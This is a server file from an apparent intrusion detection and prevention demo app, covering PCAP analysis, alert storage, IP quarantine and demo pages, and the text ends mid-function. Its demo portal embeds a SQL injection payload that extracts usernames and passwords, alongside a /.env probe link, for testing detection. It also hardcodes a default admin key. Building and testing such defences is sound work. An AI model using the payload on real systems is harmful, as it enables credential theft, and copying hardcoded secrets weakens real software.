import express from 'express';
import fs from 'fs';
import os from 'os';
import path from 'path';
import crypto from 'crypto';
import childProcess from 'child_process';
import { promisify } from 'node:util';
import { DatabaseSync } from 'node:sqlite';
import { createServer as createViteServer } from 'vite';
import { extractFlowsFromPcapBuffer, MAX_UPLOAD_BYTES, PcapValidationError } from './src/lib/pcapExtractor';
import {
  buildLivePcapMicroBatch,
  buildSingleQueryPcapBuffer,
  type DemoQueryScenario,
  recordLiveHttpPacket,
} from './src/lib/liveGenerator';
import type { Alert, IpsQueryLogEntry, IpsStatusResponse, LiveCaptureMode, LiveCaptureStatus } from './src/types';
import {
  computeShannonEntropy,
  HONEYPOT_PATHS,
  inspectEntropyAndObfuscation,
  inspectHoneypotTrap,
} from './src/lib/securityLayers';

const PORT = process.env.PORT ? parseInt(process.env.PORT, 10) : 3000;
const DB_PATH = process.env.HYBRID_IDS_DB || path.resolve(process.cwd(), 'data/hybrid_ids.db');
const RULES_PATH = process.env.SURICATA_RULES_PATH || path.resolve(process.cwd(), 'suricata/rules/local.rules');
const MODEL_PATH = process.env.ML_MODEL_PATH || path.resolve(process.cwd(), 'models/rf_model.json');
const EVAL_PATH = process.env.ML_EVAL_PATH || path.resolve(process.cwd(), 'models/evaluation.json');

const execFileAsync = promisify(childProcess.execFile);
const PYTHON_CMD = process.env.PYTHON_BIN || (process.platform === 'win32' ? 'python' : 'python3');
const ADMIN_API_KEY = process.env.ADMIN_API_KEY || 'hybrid-ids-admin-secret';

function getClientIp(req: express.Request): string {
  const raw = req.socket.remoteAddress || '127.0.0.1';
  const stripped = raw.replace(/^::ffff:/, '');
  return stripped === '::1' ? '127.0.0.1' : stripped;
}

function isLocalhostIp(ip: string): boolean {
  return ip === '127.0.0.1' || ip === '::1';
}

function safeDecode(value: string): string {
  try {
    return decodeURIComponent(value);
  } catch {
    return value;
  }
}

function escapeHtml(value: string): string {
  return value
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function renderQuarantineHtml(ip: string, reason: string, riskScore: number, expiresAt?: string | null): string {
  const expiryLabel = expiresAt ? `${new Date(expiresAt).toISOString()} (UTC)` : 'Permanent (manual Unban required)';
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>403 Quarantined — Hybrid IPS</title>
  <style>
    body{font-family:system-ui,-apple-system,sans-serif;background:#0f172a;color:#f8fafc;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0;padding:1rem}
    .card{max-width:560px;width:100%;background:#1e293b;border:1px solid #dc2626;border-radius:12px;padding:2rem;box-shadow:0 20px 50px rgba(0,0,0,.4)}
    .badge{display:inline-block;background:#991b1b;color:#fecaca;font-weight:700;font-size:.75rem;letter-spacing:.08em;padding:.3rem .65rem;border-radius:999px;margin-bottom:1rem}
    h1{margin:0 0 .5rem;font-size:1.5rem}
    p{color:#cbd5e1;line-height:1.5;margin:.5rem 0}
    .meta{margin-top:1.25rem;background:#0f172a;border:1px solid #334155;border-radius:8px;padding:1rem;font-family:ui-monospace,monospace;font-size:.85rem;color:#e2e8f0}
    .meta div{margin:.3rem 0}
    .hint{margin-top:1.25rem;font-size:.85rem;color:#94a3b8}
  </style>
</head>
<body>
  <div class="card">
    <div class="badge">HTTP 403 &bull; LAYER 0 AUTO-QUARANTINE</div>
    <h1>Access Blocked</h1>
    <p>Your IP address has been quarantined by the Hybrid IPS active prevention engine. All requests to protected routes are dropped before reaching the application.</p>
    <div class="meta">
      <div><strong>Client IP:</strong> ${escapeHtml(ip)}</div>
      <div><strong>Reason:</strong> ${escapeHtml(reason)}</div>
      <div><strong>Risk Score:</strong> ${riskScore}/100 (Critical)</div>
      <div><strong>Expires:</strong> ${escapeHtml(expiryLabel)}</div>
      <div><strong>Enforcement:</strong> App-level Layer 0 Pre-Filter</div>
    </div>
    <p class="hint">Ask the defender on System A to click <strong>Unban</strong> next to this IP in the Hybrid IDS Dashboard, then refresh this page.</p>
  </div>
</body>
</html>`;
}

function renderDemoPortalHtml(ip: string, blockModeOn: boolean): string {
  const modeText = blockModeOn ? 'BLOCK MODE: ON (IPS Active)' : 'BLOCK MODE: OFF (IDS Monitor Only)';
  const modeColor = blockModeOn ? '#fca5a5' : '#fde68a';
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>Protected Demo Portal — Hybrid IPS</title>
  <style>
    body{font-family:system-ui,-apple-system,sans-serif;background:#f8fafc;color:#0f172a;margin:0;padding:2rem}
    .wrap{max-width:720px;margin:0 auto;background:#fff;border:1px solid #e2e8f0;border-radius:12px;padding:2rem;box-shadow:0 4px 20px rgba(15,23,42,.06)}
    .ok{display:inline-block;background:#dcfce7;color:#166534;font-weight:700;font-size:.78rem;padding:.3rem .7rem;border-radius:999px}
    .mode{display:inline-block;background:#1e293b;color:${modeColor};font-size:.78rem;padding:.3rem .7rem;border-radius:999px;margin-left:.4rem}
    h1{margin:.9rem 0 .4rem;font-size:1.5rem}
    p{color:#475569;line-height:1.5}
    .ip{font-family:ui-monospace,monospace;background:#f1f5f9;padding:.15rem .4rem;border-radius:4px;color:#0f172a}
    .actions{display:grid;gap:.75rem;margin-top:1.5rem}
    a.btn{display:block;text-decoration:none;padding:.85rem 1rem;border-radius:8px;border:1px solid #cbd5e1;color:#0f172a;font-weight:600;background:#fff}
    a.btn:hover{background:#f8fafc}
    a.danger{border-color:#fca5a5;background:#fef2f2;color:#991b1b}
    a.danger:hover{background:#fee2e2}
    .note{margin-top:1.5rem;font-size:.85rem;color:#64748b}
  </style>
</head>
<body>
  <div class="wrap">
    <div>
      <span class="ok">HTTP 200 &bull; ACCESS GRANTED</span>
      <span class="mode">${escapeHtml(modeText)}</span>
    </div>
    <h1>Hybrid IPS Protected Demo App</h1>
    <p>Connected from real client IP <span class="ip">${escapeHtml(ip)}</span>. Because this IP is not quarantined, normal requests pass through.</p>
    <div class="actions">
      <a class="btn" href="/api/demo/products?q=laptop">1. Safe Request: GET /api/demo/products?q=laptop</a>
      <a class="btn danger" href="/api/demo/products?q=1%27%20UNION%20SELECT%20username,password%20FROM%20users--">2. SQL Injection Attack (Layer 1 Suricata)</a>
      <a class="btn danger" href="/.env">3. Honeypot Decoy Probe: GET /.env (Layer 3A)</a>
    </div>
    <p class="note">After triggering an attack while Block Mode is ON, refresh <strong>/demo</strong> to verify Layer 0 blocks even this normal page with HTTP 403 QUARANTINED.</p>
  </div>
</body>
</html>`;
}

function requireAdminAuth(req: express.Request, res: express.Response, next: express.NextFunction): void {
  const authHeader = req.headers['authorization'];
  const apiKeyHeader = req.headers['x-api-key'];
  const token = authHeader?.startsWith('Bearer ')
    ? authHeader.slice(7)
    : typeof apiKeyHeader === 'string'
      ? apiKeyHeader
      : undefined;

  if (!token || token !== ADMIN_API_KEY) {
    res.status(401).json({ detail: 'Unauthorized: Valid X-API-Key or Bearer authorization required.' });
    return;
  }
  next();
}

// Runtime flags for testing Scenario D (Suricata unavailable / ML model missing) via UI or API
let runtimeSuricataUnavailable = process.env.SURICATA_UNAVAILABLE === '1';
let runtimeModelMissing = process.env.ML_MODEL_MISSING === '1';

// Live Capture stream state
let liveState: LiveCaptureStatus = {
  active: false,
  mode: 'mixed',
  window_count: 0,
  packets_captured: 0,
  flows_analyzed: 0,
  threats_detected: 0,
  is_fishy: false,
  status_headline: 'Live capture idle',
  status_detail: 'Click Start Live Capture to monitor real-time network traffic windows.',
  latest_alert: null,
  last_job_id: null,
};

const parsedEnvTtl = Number.parseInt(process.env.IPS_DEFAULT_TTL_MINUTES || '15', 10);
const DEFAULT_QUARANTINE_TTL_MINUTES = Number.isFinite(parsedEnvTtl) && parsedEnvTtl >= 0 ? parsedEnvTtl : 15;

// Active IPS Firewall / Prevention State (quarantine & settings persisted in SQLite)
const ipsState: IpsStatusResponse = {
  block_mode_enabled: false,
  default_ttl_minutes: DEFAULT_QUARANTINE_TTL_MINUTES,
  blocked_ips: [],
  quarantined_ips: [],
  stats: {
    total_queries: 0,
    safe_allowed: 0,
    attacks_unblocked: 0,
    attacks_blocked: 0,
    quarantine_drops: 0,
  },
  recent_logs: [],
};

fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
const db = new DatabaseSync(DB_PATH);

db.exec(`
  CREATE TABLE IF NOT EXISTS jobs (
    id TEXT PRIMARY KEY,
    filename TEXT NOT NULL,
    status TEXT NOT NULL,
    progress INTEGER NOT NULL DEFAULT 0,
    error TEXT,
    suricata_status TEXT NOT NULL DEFAULT 'ok',
    model_status TEXT NOT NULL DEFAULT 'ok',
    created_at TEXT NOT NULL,
    total_flows INTEGER NOT NULL DEFAULT 0,
    total_alerts INTEGER NOT NULL DEFAULT 0,
    signature_alerts INTEGER NOT NULL DEFAULT 0,
    ml_alerts INTEGER NOT NULL DEFAULT 0,
    processing_time_ms REAL NOT NULL DEFAULT 0,
    flows_per_sec REAL NOT NULL DEFAULT 0
  );

  CREATE TABLE IF NOT EXISTS flows (
    id TEXT PRIMARY KEY,
    job_id TEXT NOT NULL,
    timestamp TEXT NOT NULL,
    src_ip TEXT NOT NULL,
    src_port INTEGER NOT NULL,
    dst_ip TEXT NOT NULL,
    dst_port INTEGER NOT NULL,
    protocol TEXT NOT NULL,
    features_json TEXT NOT NULL,
    classification TEXT NOT NULL
  );

  CREATE TABLE IF NOT EXISTS alerts (
    id TEXT PRIMARY KEY,
    job_id TEXT NOT NULL,
    timestamp TEXT NOT NULL,
    src_ip TEXT NOT NULL,
    src_port INTEGER NOT NULL,
    dst_ip TEXT NOT NULL,
    dst_port INTEGER NOT NULL,
    protocol TEXT NOT NULL,
    detection_method TEXT NOT NULL,
    signature_id TEXT,
    signature_msg TEXT,
    ml_label TEXT,
    ml_probability REAL,
    risk_score REAL NOT NULL,
    category TEXT NOT NULL,
    score_breakdown_json TEXT NOT NULL,
    explanation TEXT NOT NULL,
    evidence_json TEXT NOT NULL,
    rule_version TEXT,
    model_version TEXT
  );

  CREATE TABLE IF NOT EXISTS quarantined_ips (
    ip TEXT PRIMARY KEY,
    reason TEXT NOT NULL,
    quarantined_at TEXT NOT NULL,
    expires_at TEXT,
    trigger_layer TEXT NOT NULL,
    risk_score REAL NOT NULL,
    blocked_attempts INTEGER NOT NULL DEFAULT 0
  );

  CREATE TABLE IF NOT EXISTS ips_settings (
    id INTEGER PRIMARY KEY CHECK (id = 1),
    block_mode_enabled INTEGER NOT NULL DEFAULT 0,
    default_ttl_minutes INTEGER NOT NULL DEFAULT 15
  );
`);

function saveIpsSettings(): void {
  db.prepare(
    `INSERT OR REPLACE INTO ips_settings (id, block_mode_enabled, default_ttl_minutes) VALUES (1, ?, ?)`,
  ).run(ipsState.block_mode_enabled ? 1 : 0, ipsState.default_ttl_minutes ?? DEFAULT_QUARANTINE_TTL_MINUTES);
}

function pruneExpiredQuarantine(): void {
  const nowIso = new Date().toISOString();
  const expiredRows = db
    .prepare(`SELECT ip FROM quarantined_ips WHERE expires_at IS NOT NULL AND expires_at <= ?`)
    .all(nowIso) as Array<{ ip: string }>;
  if (expiredRows.length === 0) return;

  db.prepare(`DELETE FROM quarantined_ips WHERE expires_at IS NOT NULL AND expires_at <= ?`).run(nowIso);
  const expiredSet = new Set(expiredRows.map((r) => String(r.ip)));
  ipsState.quarantined_ips = ipsState.quarantined_ips.filter((q) => !expiredSet.has(q.ip));
  ipsState.blocked_ips = ipsState.blocked_ips.filter((ip) => !expiredSet.has(ip));
}

function loadIpsStateFromDb(): void {
  const settings = db
    .prepare(`SELECT block_mode_enabled, default_ttl_minutes FROM ips_settings WHERE id = 1`)
    .get() as { block_mode_enabled?: number; default_ttl_minutes?: number } | undefined;
  if (settings) {
    ipsState.block_mode_enabled = Boolean(settings.block_mode_enabled);
    if (typeof settings.default_ttl_minutes === 'number' && settings.default_ttl_minutes >= 0) {
      ipsState.default_ttl_minutes = settings.default_ttl_minutes;
    }
  } else {
    saveIpsSettings();
  }

  pruneExpiredQuarantine();
  const rows = db
    .prepare(`SELECT * FROM quarantined_ips ORDER BY quarantined_at DESC`)
    .all() as Array<Record<string, unknown>>;
  ipsState.quarantined_ips = rows.map((r) => ({
    ip: String(r.ip),
    reason: String(r.reason),
    quarantined_at: String(r.quarantined_at),
    expires_at: r.expires_at !== null && r.expires_at !== undefined ? String(r.expires_at) : null,
    trigger_layer: (r.trigger_layer as 'signature' | 'ml' | 'entropy' | 'honeypot') || 'signature',
    risk_score: Number(r.risk_score),
    blocked_attempts: Number(r.blocked_attempts ?? 0),
  }));
  ipsState.blocked_ips = ipsState.quarantined_ips.map((q) => q.ip);
}

function persistQuarantineIncrement(ip: string, blockedAttempts: number): void {
  db.prepare(`UPDATE quarantined_ips SET blocked_attempts = ? WHERE ip = ?`).run(blockedAttempts, ip);
}

function clearAllQuarantineDb(): void {
  db.prepare(`DELETE FROM quarantined_ips`).run();
  ipsState.quarantined_ips = [];
  ipsState.blocked_ips = [];
}

function removeQuarantineIpDb(ip: string): void {
  db.prepare(`DELETE FROM quarantined_ips WHERE ip = ?`).run(ip);
  ipsState.blocked_ips = ipsState.blocked_ips.filter((x) => x !== ip);
  ipsState.quarantined_ips = ipsState.quarantined_ips.filter((x) => x.ip !== ip);
}

loadIpsStateFromDb();

for (const alterSql of [
  `ALTER TABLE jobs ADD COLUMN processing_time_ms REAL NOT NULL DEFAULT 0`,
  `ALTER TABLE jobs ADD COLUMN flows_per_sec REAL NOT NULL DEFAULT 0`,
  `ALTER TABLE jobs ADD COLUMN pcap_size_bytes INTEGER NOT NULL DEFAULT 0`,
  `ALTER TABLE alerts ADD COLUMN analyst_status TEXT NOT NULL DEFAULT 'open'`,
  `ALTER TABLE alerts ADD COLUMN analyst_notes TEXT`,
]) {
  try {
    db.exec(alterSql);
  } catch {
    // column already exists
  }
}

function getHealthStatus(): {
  suricata: 'ok' | 'unavailable';
  model: 'ok' | 'missing';
  database: 'ok' | 'error';
} {
  const suriOk = !runtimeSuricataUnavailable && fs.existsSync(RULES_PATH);
  const modelOk = !runtimeModelMissing && fs.existsSync(MODEL_PATH);
  let dbOk = true;
  try {
    db.prepare('SELECT 1').get();
  } catch {
    dbOk = false;
  }
  return {
    suricata: suriOk ? 'ok' : 'unavailable',
    model: modelOk ? 'ok' : 'missing',
    database: dbOk ? 'ok' : 'error',
  };
}

type WorkerResponse = {
  id?: number;
  ok: boolean;
  job_id?: string;
  processing_time_ms?: number;
  data?: unknown;
  error?: string;
};

let pythonWorker: childProcess.ChildProcessWithoutNullStreams | null = null;
let workerStdoutBuf = '';
let workerNextId = 1;
const workerPending = new Map<
  number,
  { resolve: (value: WorkerResponse) => void; reject: (err: Error) => void; timer: NodeJS.Timeout }
>();

function rejectAllWorkerPending(err: Error): void {
  for (const [, entry] of workerPending) {
    clearTimeout(entry.timer);
    entry.reject(err);
  }
  workerPending.clear();
}

function ensurePythonWorker(): childProcess.ChildProcessWithoutNullStreams {
  if (pythonWorker && !pythonWorker.killed && pythonWorker.exitCode === null) {
    return pythonWorker;
  }
  const proc = childProcess.spawn(PYTHON_CMD, ['-u', '-m', 'backend.app.worker'], {
    cwd: process.cwd(),
    env: { ...process.env, PYTHONUNBUFFERED: '1' },
    stdio: ['pipe', 'pipe', 'pipe'],
  });
  workerStdoutBuf = '';

  proc.stdout.on('data', (chunk: Buffer) => {
    workerStdoutBuf += chunk.toString('utf-8');
    let nlIdx = workerStdoutBuf.indexOf('\n');
    while (nlIdx !== -1) {
      const line = workerStdoutBuf.slice(0, nlIdx).trim();
      workerStdoutBuf = workerStdoutBuf.slice(nlIdx + 1);
      if (line) {
        try {
          const msg = JSON.parse(line) as WorkerResponse;
          if (typeof msg.id === 'number') {
            const pending = workerPending.get(msg.id);
            if (pending) {
              clearTimeout(pending.timer);
              workerPending.delete(msg.id);
              pending.resolve(msg);
            }
          }
        } catch {
          // ignore malformed non-protocol line
        }
      }
      nlIdx = workerStdoutBuf.indexOf('\n');
    }
  });

  proc.on('error', (err) => {
    if (pythonWorker === proc) pythonWorker = null;
    rejectAllWorkerPending(err);
  });

  proc.on('exit', (code, signal) => {
    if (pythonWorker === proc) pythonWorker = null;
    rejectAllWorkerPending(new Error(`Python worker exited (code=${code}, signal=${signal})`));
  });

  pythonWorker = proc;
  return proc;
}

function shutdownPythonWorker(): void {
  if (pythonWorker && !pythonWorker.killed) {
    try {
      pythonWorker.kill();
    } catch {
      // ignore cleanup error
    }
  }
  pythonWorker = null;
}

process.once('exit', shutdownPythonWorker);
process.once('SIGINT', () => {
  shutdownPythonWorker();
  process.exit(0);
});
process.once('SIGTERM', () => {
  shutdownPythonWorker();
  process.exit(0);
});

async function callPythonWorker(payload: Record<string, unknown>, timeoutMs = 30_000): Promise<WorkerResponse> {
  const proc = ensurePythonWorker();
  const id = workerNextId++;
  return new Promise<WorkerResponse>((resolve, reject) => {
    const timer = setTimeout(() => {
      workerPending.delete(id);
      reject(new Error(`Python worker request timed out after ${timeoutMs}ms`));
    }, timeoutMs);
    workerPending.set(id, { resolve, reject, timer });
    proc.stdin.write(`${JSON.stringify({ ...payload, id })}\n`, 'utf-8', (err) => {
      if (err) {
        clearTimeout(timer);
        workerPending.delete(id);
        reject(err);
      }
    });
  });
}

/**
 * Single Source of Truth Pipeline Delegation:
 * Dispatches PCAP processing to the persistent Python worker (`backend.app.worker`)
 * so config, Suricata rules, and the Random Forest model stay cached in memory.
 * Falls back to one-shot `python -m backend.app.main` if the worker fails.
 */
async function runPcapJobPipeline(
  filename: string,
  buf: Buffer,
  customJobId?: string,
  customCreatedAt?: string,
): Promise<string> {
  const jobId = customJobId || `job-${crypto.randomUUID().slice(0, 8)}`;
  const createdAt = customCreatedAt || new Date().toISOString();
  const health = getHealthStatus();

  const tmpDir = os.tmpdir();
  const tmpFile = path.join(tmpDir, `hybrid_ids_${jobId}_${Date.now()}.pcap`);
  fs.writeFileSync(tmpFile, buf);

  try {
    try {
      const workerResp = await callPythonWorker({
        op: 'process_pcap',
        pcap_file: tmpFile,
        filename,
        job_id: jobId,
        created_at: createdAt,
        db_path: DB_PATH,
        suricata_unavailable: health.suricata === 'unavailable',
        model_missing: health.model === 'missing',
      });
      if (!workerResp.ok) {
        throw new Error(workerResp.error || 'Worker pipeline error');
      }
      return workerResp.job_id || jobId;
    } catch {
      const args = [
        '-m',
        'backend.app.main',
        '--pcap-file',
        tmpFile,
        '--filename',
        filename,
        '--job-id',
        jobId,
        '--created-at',
        createdAt,
        '--db-path',
        DB_PATH,
      ];
      if (health.suricata === 'unavailable') {
        args.push('--suricata-unavailable');
      }
      if (health.model === 'missing') {
        args.push('--model-missing');
      }

      const { stdout } = await execFileAsync(PYTHON_CMD, args, {
        cwd: process.cwd(),
        encoding: 'utf-8',
        timeout: 30_000,
        maxBuffer: 10 * 1024 * 1024,
      });
      const parsed = JSON.parse(stdout.trim()) as { job_id: string };
      return parsed.job_id || jobId;
    }
  } finally {
    if (fs.existsSync(tmpFile)) {
      try {
        fs.unlinkSync(tmpFile);
      } catch {
        // ignore cleanup error
      }
    }
  }
}

async function seedInitialSampleJobsIfEmpty(): Promise<void> {
  const sampleSpecs = [
    { file: 'attack_signature.pcap', id: 'job-scenario-a', offsetMin: -15 },
    { file: 'suspicious_unmatched_ml.pcap', id: 'job-scenario-b', offsetMin: -10 },
    { file: 'benign_traffic.pcap', id: 'job-scenario-c', offsetMin: -5 },
  ];

  for (const sp of sampleSpecs) {
    const fullPath = path.resolve(process.cwd(), 'samples', sp.file);
    if (fs.existsSync(fullPath)) {
      const ts = new Date(Date.now() + sp.offsetMin * 60_000).toISOString();
      await runPcapJobPipeline(sp.file, fs.readFileSync(fullPath), sp.id, ts);
    }
  }
}

function rowToAlert(r: Record<string, unknown>): Alert {
  return {
    id: String(r.id),
    job_id: String(r.job_id),
    timestamp: String(r.timestamp),
    src_ip: String(r.src_ip),
    src_port: Number(r.src_port),
    dst_ip: String(r.dst_ip),
    dst_port: Number(r.dst_port),
    protocol: String(r.protocol),
    detection_method: (r.detection_method as 'signature' | 'ml') || 'signature',
    signature_id: r.signature_id !== null && r.signature_id !== undefined ? String(r.signature_id) : null,
    signature_msg: r.signature_msg !== null && r.signature_msg !== undefined ? String(r.signature_msg) : null,
    ml_label: r.ml_label !== null && r.ml_label !== undefined ? String(r.ml_label) : null,
    ml_probability: r.ml_probability !== null && r.ml_probability !== undefined ? Number(r.ml_probability) : null,
    risk_score: Number(r.risk_score),
    category: r.category as Alert['category'],
    score_breakdown: JSON.parse(String(r.score_breakdown_json || '{}')),
    explanation: String(r.explanation),
    evidence: JSON.parse(String(r.evidence_json || '{}')),
    rule_version: r.rule_version !== null && r.rule_version !== undefined ? String(r.rule_version) : null,
    model_version: r.model_version !== null && r.model_version !== undefined ? String(r.model_version) : null,
    analyst_status: (r.analyst_status as Alert['analyst_status']) || 'open',
    analyst_notes: r.analyst_notes !== null && r.analyst_notes !== undefined ? String(r.analyst_notes) : null,
  };
}

function parseMultipartFile(reqBody: Buffer, contentType: string): { filename: string; fileBuffer: Buffer } {
  const boundaryMatch = contentType.match(/boundary=(?:"([^"]+)"|([^;]+))/i);
  if (!boundaryMatch) {
    throw new PcapValidationError('Missing multipart boundary in upload request.');
  }
  const boundary = `--${boundaryMatch[1] || boundaryMatch[2]}`;
  const boundaryBuf = Buffer.from(boundary, 'latin1');

  const firstIdx = reqBody.indexOf(boundaryBuf);
  if (firstIdx === -1) {
    throw new PcapValidationError('Invalid multipart payload.');
  }

  let pos = firstIdx + boundaryBuf.length;
  while (pos < reqBody.length) {
    if (reqBody.subarray(pos, pos + 2).toString('latin1') === '--') break;
    if (reqBody.subarray(pos, pos + 2).toString('latin1') === '\r\n') pos += 2;

    const headerEnd = reqBody.indexOf(Buffer.from('\r\n\r\n', 'latin1'), pos);
    if (headerEnd === -1) break;

    const headersText = reqBody.subarray(pos, headerEnd).toString('utf-8');
    const dataStart = headerEnd + 4;
    const nextBoundaryIdx = reqBody.indexOf(boundaryBuf, dataStart);
    if (nextBoundaryIdx === -1) break;

    // Strip trailing \r\n before next boundary
    const dataEnd = nextBoundaryIdx - 2;
    const fnameMatch = headersText.match(/filename="([^"]*)"/i);
    if (fnameMatch) {
      const filename = fnameMatch[1] || 'upload.pcap';
      const fileBuffer = reqBody.subarray(dataStart, Math.max(dataStart, dataEnd));
      return { filename, fileBuffer };
    }
    pos = nextBoundaryIdx + boundaryBuf.length;
  }

  throw new PcapValidationError('Multipart field "file" not found in upload request.');
}

async function startServer() {
  await seedInitialSampleJobsIfEmpty();

  const app = express();
  app.use(express.json({ limit: '10mb' }));

  // Layer 0 Global App-Level IP Quarantine Pre-Filter
  // When Block Mode is ON, quarantined remote IPs are dropped with HTTP 403 on all protected routes
  // (keeping /api/health open for reachability checks, and keeping localhost admin routes accessible).
  app.use((req, res, next) => {
    if (!ipsState.block_mode_enabled) {
      next();
      return;
    }

    const reqPath = req.path;
    const isProtectedDemoRoute =
      reqPath === '/demo' ||
      reqPath === '/api/demo' ||
      reqPath.startsWith('/api/demo/') ||
      HONEYPOT_PATHS.includes(reqPath);

    if (reqPath === '/api/health' || reqPath === '/api/ips/query') {
      next();
      return;
    }

    const clientIp = getClientIp(req);
    if (isLocalhostIp(clientIp) && !isProtectedDemoRoute) {
      next();
      return;
    }

    pruneExpiredQuarantine();
    const existingQuarantine = ipsState.quarantined_ips.find((q) => q.ip === clientIp);
    if (!existingQuarantine) {
      next();
      return;
    }

    existingQuarantine.blocked_attempts += 1;
    persistQuarantineIncrement(clientIp, existingQuarantine.blocked_attempts);
    ipsState.stats.total_queries += 1;
    ipsState.stats.attacks_blocked += 1;
    ipsState.stats.quarantine_drops += 1;

    const detail = `IP Auto-Quarantine Pre-Filter (Banned for: ${existingQuarantine.reason})`;
    const qEntry: IpsQueryLogEntry = {
      id: `ips-${crypto.randomUUID().slice(0, 8)}`,
      timestamp: new Date().toISOString(),
      query_type: 'ATTACK',
      scenario: 'quarantine_repeat_probe',
      label: `Blocked ${req.method} ${reqPath}`,
      src_ip: clientIp,
      dst_ip: '10.0.0.50',
      dst_port: PORT,
      payload_summary: `${req.method} ${safeDecode(req.originalUrl || req.url)} HTTP/1.1`,
      detection_engine: 'quarantine',
      detection_detail: detail,
      shannon_entropy: 0,
      risk_score: 100,
      category: 'Critical',
      action: 'QUARANTINED',
      http_status: 403,
      alert_id: null,
    };
    ipsState.recent_logs.unshift(qEntry);
    if (ipsState.recent_logs.length > 40) {
      ipsState.recent_logs.length = 40;
    }

    const accept = String(req.headers.accept || '');
    if (accept.includes('text/html') && !reqPath.startsWith('/api/')) {
      res.status(403).setHeader('Content-Type', 'text/html; charset=utf-8');
      res.send(renderQuarantineHtml(clientIp, existingQuarantine.reason, 100, existingQuarantine.expires_at));
      return;
    }

    res.status(403).json({
      action: 'QUARANTINED',
      http_status: 403,
      ip: clientIp,
      reason: existingQuarantine.reason,
      expires_at: existingQuarantine.expires_at ?? null,
      risk_score: 100,
      detail,
    });
  });

  // Capture real incoming HTTP requests (URL, query string, User-Agent) into live packet buffer
  app.use((req, _res, next) => {
    if (!req.path.startsWith('/api/live') && !req.path.startsWith('/node_modules') && !req.path.startsWith('/src')) {
      const rawUrl = decodeURIComponent(req.originalUrl || req.url);
      const ua = String(req.headers['user-agent'] || 'Mozilla/5.0');
      const customHdr = String(req.headers['x-api-version'] || '');
      const rawHttp = `${req.method} ${rawUrl} HTTP/1.1\r\nHost: localhost:3000\r\nUser-Agent: ${ua}\r\n${
        customHdr ? `X-Api-Version: ${customHdr}\r\n` : ''
      }\r\n`;
      recordLiveHttpPacket({
        ts: Date.now() / 1000,
        srcIp: req.socket.remoteAddress || '127.0.0.1',
        srcPort: req.socket.remotePort || 55000,
        dstIp: '10.0.0.50',
        dstPort: 3000,
        rawHttpPayload: rawHttp,
      });
    }
    next();
  });

  // 1. GET /api/health
  app.get('/api/health', (_req, res) => {
    res.json(getHealthStatus());
  });

  // 1b. GET /api/config (authoritative config from persistent Python worker)
  app.get('/api/config', async (_req, res) => {
    try {
      const workerResp = await callPythonWorker({ op: 'get_config' }, 5000);
      if (workerResp.ok && workerResp.data) {
        res.json(workerResp.data);
        return;
      }
      throw new Error(workerResp.error || 'Worker config error');
    } catch {
      try {
        const { stdout } = await execFileAsync(PYTHON_CMD, ['-m', 'backend.app.main', '--get-config'], {
          cwd: process.cwd(),
          encoding: 'utf-8',
          timeout: 5000,
        });
        res.json(JSON.parse(stdout.trim()));
      } catch (err) {
        const msg = err instanceof Error ? err.message : String(err);
        res.status(500).json({ detail: msg });
      }
    }
  });

  // Live Traffic Capture & Automatic Anomaly Detection Endpoints
  async function executeLiveCaptureWindow(modeToRun: LiveCaptureMode): Promise<LiveCaptureStatus> {
    const nextWin = liveState.window_count + 1;
    const batch = buildLivePcapMicroBatch(modeToRun, nextWin);
    const jobId = await runPcapJobPipeline(batch.filename, batch.buffer, `live-win-${nextWin}-${Date.now().toString().slice(-4)}`);

    const jobRow = db.prepare(`SELECT * FROM jobs WHERE id = ?`).get(jobId) as Record<string, unknown>;
    const alertRows = db
      .prepare(`SELECT * FROM alerts WHERE job_id = ? ORDER BY risk_score DESC LIMIT 1`)
      .all(jobId) as Array<Record<string, unknown>>;

    const flowsInWin = Number(jobRow?.total_flows ?? 0);
    const alertsInWin = Number(jobRow?.total_alerts ?? 0);
    const topAlert = alertRows.length > 0 ? rowToAlert(alertRows[0]) : null;

    let headline = 'Live Traffic Normal — All flows look clean';
    let detail = `Window #${nextWin} (${batch.liveHttpIncluded > 0 ? `${batch.liveHttpIncluded} real server HTTP packet(s) + ` : ''}lab capture): Analyzed ${batch.packetCount} packets across ${flowsInWin} flows. 0 threats detected.`;
    let isFishy = false;

    if (topAlert) {
      isFishy = true;
      const campaign = topAlert.evidence?.campaign_correlation as
        | { is_multi_stage_campaign?: boolean; campaign_id?: string; correlated_alert_count?: number; stages_detected?: string[] }
        | undefined;
      if (campaign?.is_multi_stage_campaign) {
        headline = `Multi-Stage Kill-Chain Campaign Detected! (${campaign.campaign_id}) — Risk ${topAlert.risk_score}/100 (${topAlert.category})`;
        detail = `Correlated ${campaign.correlated_alert_count} alerts from ${topAlert.src_ip} across ${(campaign.stages_detected || []).join(' + ')}. Context automatically boosted to 1.00.`;
      } else if (topAlert.detection_method === 'signature') {
        headline = `Something fishy is going on! ${topAlert.signature_msg || 'Signature Attack'} Detected`;
        detail = `Caught ${topAlert.src_ip}:${topAlert.src_port} -> ${topAlert.dst_ip}:${topAlert.dst_port} (${topAlert.protocol}) matching Suricata rule [${topAlert.signature_id}] "${topAlert.signature_msg}" — Risk Score ${topAlert.risk_score}/100 (${topAlert.category}).`;
      } else {
        const probPct = topAlert.ml_probability !== null ? Math.round(topAlert.ml_probability * 100) : 0;
        const topFeat = Array.isArray(topAlert.evidence?.top_contributing_features) && topAlert.evidence.top_contributing_features.length > 0
          ? ` (top tree-path driver: ${(topAlert.evidence.top_contributing_features[0] as { feature: string }).feature})`
          : '';
        headline = `Something fishy is going on! Zero-Signature Anomaly (${probPct}% ML Confidence)`;
        detail = `Unmatched flow ${topAlert.src_ip}:${topAlert.src_port} -> ${topAlert.dst_ip}:${topAlert.dst_port} (${topAlert.protocol}) bypassed Suricata but triggered Random Forest ML${topFeat} — Risk Score ${topAlert.risk_score}/100 (${topAlert.category}).`;
      }
    }

    liveState = {
      ...liveState,
      window_count: nextWin,
      packets_captured: liveState.packets_captured + batch.packetCount,
      flows_analyzed: liveState.flows_analyzed + flowsInWin,
      threats_detected: liveState.threats_detected + alertsInWin,
      is_fishy: isFishy,
